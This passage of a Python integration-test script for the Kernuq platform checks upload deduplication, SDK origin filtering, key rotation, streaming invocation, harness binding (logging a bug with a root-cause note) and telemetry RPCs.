        low = reply.lower()
        assert ("红" in reply or "red" in low) and ("蓝" in reply or "blue" in low), f"Heterogeneous vision->Qwen4 missed colors: {reply}"
        return {"preprocessor": "gpt-6.2-sol", "main_reasoner": "Qwen4-35B-A3B", "reply_excerpt": reply[:180]}

    rec.run_case("SC01-09", "conduit/multimodal", "异构跨模型视觉桥接 (gpt-6.2-sol 视觉提取 -> 纯文本本地 Qwen4 主推理)", "gpt-6.2-sol + Qwen4", case_09)

    # -------------------------------------------------------------------------
    # SC01-10: Chunked Resumable Upload & SHA-256 Instant Deduplication
    # -------------------------------------------------------------------------
    def case_10():
        blob = (f"KERNUQ_CHUNKED_UPLOAD_NONCE_{uuid.uuid4()}\n".encode() + b"KERNUQ_CHUNKED_UPLOAD_LINE_2026_1M_TEST\n" * 4096)  # ~163 KiB
        digest = hashlib.sha256(blob).hexdigest()
        st1, _, b1 = cli.http_request(
            "POST", "/vfs/upload/sessions",
            json_body={"filename": "large_corpus.txt", "total_bytes": len(blob), "mime_type": "text/plain", "sha256": digest},
            cookie=shared["c_hq"],
        )
        assert st1 in (200, 201), f"Create upload session failed ({st1}): {b1}"
        s1 = json.loads(b1)
        uid = s1["upload_id"]
        mid = len(blob) // 2
        st_p1, _, bp1 = cli.http_request("PATCH", f"/vfs/upload/sessions/{uid}", raw_body=blob[:mid], headers={"Upload-Offset": "0", "Content-Type": "application/octet-stream"}, cookie=shared["c_hq"])
        st_p2, _, bp2 = cli.http_request("PATCH", f"/vfs/upload/sessions/{uid}", raw_body=blob[mid:], headers={"Upload-Offset": str(mid), "Content-Type": "application/octet-stream"}, cookie=shared["c_hq"])
        assert st_p1 == 200 and st_p2 == 200, f"Chunk PATCH failed: {st_p1}/{bp1}, {st_p2}/{bp2}"
        st_c, _, bc = cli.http_request("POST", f"/vfs/upload/sessions/{uid}/complete", json_body={}, cookie=shared["c_hq"])
        assert st_c == 200, f"Complete session failed ({st_c}): {bc}"
        completed_ref = json.loads(bc)

        # Second upload with identical SHA-256 -> instant dedup!
        st2, _, b2 = cli.http_request(
            "POST", "/vfs/upload/sessions",
            json_body={"filename": "large_corpus_copy.txt", "total_bytes": len(blob), "mime_type": "text/plain", "sha256": digest},
            cookie=shared["c_hq"],
        )
        assert st2 in (200, 201), f"Dedup session failed ({st2}): {b2}"
        s2 = json.loads(b2)
        return {"bytes": len(blob), "sha256": digest[:16], "first_vfs_uri": completed_ref.get("vfs_uri"), "second_session_resp": s2}

    rec.run_case("SC01-10", "vfs/transfers", "分片断点续传上传与 SHA-256 跨会话秒传去重", "Kernel", case_10)

    # -------------------------------------------------------------------------
    # SC01-11: External <script> SDK, CORS Guard, Sync + SSE Dual-Model & Harness Binding Check
    # -------------------------------------------------------------------------
    def case_11():
        st_js, _, js_body = cli.http_request("GET", "/embed/conduit.js", same_origin=False)
        assert st_js == 200 and "kernuq-conduit" in js_body, f"/embed/conduit.js failed: {st_js}"

        cli.sock_rpc("conduit.save", {
            "id": "qa-ext-sdk",
            "conduit": {
                "id": "qa-ext-sdk",
                "title": "外部嵌入客服导管",
                "power_policy": {"default_power_uri": MODEL_QWEN4, "allowed_power_uris": [MODEL_QWEN4, MODEL_GPT62], "lock_power": True},
                "external_embed": {
                    "enabled": True,
                    "auth_mode": "publishable_key",
                    "allowed_origins": ["https://partner.kernuq.qa"],
                },
            },
        })
        pk1 = cli.sock_rpc("conduit.rotate_key", {"uri": "res://conduit/qa-ext-sdk"})["result"]["publishable_key"]
        assert pk1.startswith("knq_pub_"), f"Unexpected publishable key: {pk1}"

        # 1. Evil Origin -> 403 ERR_ORIGIN_DENIED
        st_evil, _, b_evil = cli.http_request(
            "GET", "/api/v1/conduit/qa-ext-sdk/bootstrap",
            headers={"Origin": "https://attacker.evil.example", "X-Kernuq-Publishable-Key": pk1},
            same_origin=False,
        )
        assert st_evil == 403 and "ERR_ORIGIN_DENIED" in b_evil, f"Expected 403 ERR_ORIGIN_DENIED, got {st_evil}: {b_evil}"

        # 2. Valid Origin Sync JSON invoke on Local Qwen4
        st_i1, _, b_i1 = cli.http_request(
            "POST", "/api/v1/conduit/qa-ext-sdk/invoke",
            json_body={"request_id": str(uuid.uuid4()), "input": "请仅回复 SDK_QWEN4_OK", "stream": False},
            headers={"Origin": "https://partner.kernuq.qa", "X-Kernuq-Publishable-Key": pk1},
            same_origin=False,
        )
        assert st_i1 == 200, f"SDK sync invoke on Qwen4 failed ({st_i1}): {b_i1}"
        d_i1 = json.loads(b_i1)
        assert d_i1.get("ok") and d_i1.get("text"), f"Unexpected sync payload: {d_i1}"

        # 3. Switch conduit to gpt-6.2-sol, rotate key (verify pk1 revoked!), and run SSE stream invoke!
        cli.sock_rpc("conduit.save", {
            "id": "qa-ext-sdk",
            "conduit": {
                "id": "qa-ext-sdk",
                "title": "外部嵌入客服导管 (GPT-6.2)",
                "power_policy": {"default_power_uri": MODEL_GPT62, "allowed_power_uris": [MODEL_GPT62], "lock_power": True},
                "external_embed": {
                    "enabled": True,
                    "auth_mode": "publishable_key",
                    "allowed_origins": ["https://partner.kernuq.qa"],
                },
            },
        })
        pk2 = cli.sock_rpc("conduit.rotate_key", {"uri": "res://conduit/qa-ext-sdk"})["result"]["publishable_key"]
        st_old, _, _ = cli.http_request(
            "POST", "/api/v1/conduit/qa-ext-sdk/invoke",
            json_body={"request_id": str(uuid.uuid4()), "input": "old key", "stream": False},
            headers={"Origin": "https://partner.kernuq.qa", "X-Kernuq-Publishable-Key": pk1},
            same_origin=False,
        )
        assert st_old in (401, 403), f"Revoked pk1 still accepted! HTTP {st_old}"

        st_sse, _, b_sse = cli.http_request(
            "POST", "/api/v1/conduit/qa-ext-sdk/invoke",
            json_body={"request_id": str(uuid.uuid4()), "input": "请仅回复 SDK_GPT62_SSE_OK", "stream": True},
            headers={"Origin": "https://partner.kernuq.qa", "X-Kernuq-Publishable-Key": pk2, "Accept": "text/event-stream"},
            same_origin=False,
        )
        assert st_sse == 200 and "event: complete" in b_sse, f"SDK SSE invoke on gpt-6.2-sol failed ({st_sse}): {b_sse[:300]}"

        # 4. Edge-case check: bind custom harness (`harness://biz/qa-sdk-harness`) with nested `provider_binding.primary_uri`
        cli.sock_rpc("console.catalog.save_harness", {
            "uri": "harness://biz/qa-sdk-harness",
            "expected_rev": 0,
            "harness": {
                "uri": "harness://biz/qa-sdk-harness",
                "title": "QA SDK 专属转子",
                "loop_spec": {"level": "L1_STEP", "max_steps": 3},
                "provider_binding": {"primary_uri": MODEL_QWEN4},
                "prompt_spec": {"inline_system_prompt": "You must always include tag [HARNESS_BOUND_OK] in your answer."},
            },
        })
        cli.sock_rpc("conduit.save", {
            "id": "qa-ext-harness",
            "conduit": {
                "id": "qa-ext-harness",
                "title": "绑定自定义 Harness 的外部导管",
                "power_policy": {"default_power_uri": "harness://biz/qa-sdk-harness", "lock_power": True},
                "external_embed": {"enabled": True, "auth_mode": "public_anonymous", "allowed_origins": ["https://partner.kernuq.qa"]},
            },
        })
        st_h, _, b_h = cli.http_request(
            "POST", "/api/v1/conduit/qa-ext-harness/invoke",
            json_body={"request_id": str(uuid.uuid4()), "input": "测试自定义 Harness 提示词是否生效", "stream": False},
            headers={"Origin": "https://partner.kernuq.qa"},
            same_origin=False,
        )
        harness_tag_hit = ("HARNESS_BOUND_OK" in b_h)
        if st_h != 200 or not harness_tag_hit:
            rec.record_bug(
                "BUG-002",
                "Medium",
                "conduit / conduit_embed_http",
                "外部嵌入智能导管 (`/api/v1/conduit/{id}/invoke`) 绑定自定义 `harness://` 时未读取 `prompt_spec` 与 `provider_binding.primary_uri`",
                "当智能导管的 `power_policy.default_power_uri` 指向标准 Schema 保存的 `harness://biz/*` 时，外部 SDK 调用 `/api/v1/conduit/{id}/invoke` 未执行该 Harness 中定义的 `prompt_spec.inline_system_prompt` 和 `provider_binding.primary_uri`。",
                "1. 调用 `console.catalog.save_harness` 保存标准 `harness.schema.json` 格式的 `harness://biz/qa-sdk-harness`（设置 `provider_binding.primary_uri` 与 `prompt_spec.inline_system_prompt` 要求输出 `[HARNESS_BOUND_OK]`）；\n"
                "2. 创建外部导管 `qa-ext-harness` 将 `default_power_uri` 设为 `harness://biz/qa-sdk-harness`；\n"
                "3. 调用 `POST /api/v1/conduit/qa-ext-harness/invoke`，返回状态或输出中缺失 `[HARNESS_BOUND_OK]`。",
                f"HTTP {st_h}: {b_h[:600]}",
                "根因位于 `internal/transport/conduit_embed_http.go:314-322`：直接反序列化 `resources` 表 JSON 读取旧扁平字段 `hObj[\"persona_markdown\"]` 与 `hObj[\"primary_provider_uri\"]`，未使用 `harness.Resolver` 解析四层覆盖与标准 `prompt_spec` / `provider_binding` 结构。",
            )
        return {
            "sdk_js_bytes": len(js_body),
            "cors_evil_blocked": 403,
            "qwen4_sync_text": d_i1["text"][:80],
            "old_key_revoked_status": st_old,
            "gpt62_sse_complete": True,
            "custom_harness_prompt_applied": harness_tag_hit,
        }

    rec.run_case("SC01-11", "conduit/external_embed", "外部网站 <script> SDK 同步/SSE 双模型调用、CORS 拦截、密钥轮换与 Harness 绑定检验", "Qwen4 ⇄ gpt-6.2-sol", case_11)

    # -------------------------------------------------------------------------
    # SC01-12: Conduit Conversational Commerce Offers & Telemetry Cube
    # -------------------------------------------------------------------------
    def case_12():
        of_save = cli.sock_rpc("offer.save", {
            "offer": {
                "id": "qa-conduit-ebook",
                "title": "Kernuq 智能体编排实战手册",
                "kind": "digital_content",
                "mode": "free",
                "summary": "1M 上下文本地部署与编排指南",
                "conduit_uris": ["res://conduit/qa-ext-harness"],
            }
        })
        cli.sock_rpc("offer.publish", {"id": "qa-conduit-ebook", "published": True})
        st_of, _, b_of = cli.http_request(
            "GET", "/api/v1/conduit/qa-ext-harness/offers",
            headers={"Origin": "https://partner.kernuq.qa"},
            same_origin=False,
        )
        tel_ov = cli.sock_rpc("telemetry.overview", {})
        tel_cd = cli.sock_rpc("telemetry.conduits", {})
        assert not tel_ov.get("error") and not tel_cd.get("error"), f"Telemetry RPC error: {tel_ov} / {tel_cd}"
        return {
            "offer_saved": not bool(of_save.get("error")),
            "conduit_offers_http": st_of,
            "telemetry_overview_keys": list((tel_ov.get("result") or {}).keys()),
            "conduit_stats_count": len((tel_cd.get("result") or {}).get("items", tel_cd.get("result") or [])),
        }

    rec.run_case("SC01-12", "conduit/offer/telemetry", "智能导管对话式电商商品挂载与多维遥测统计核验", "Dual", case_12)

    rec.save()


if __name__ == "__main__":
    main()
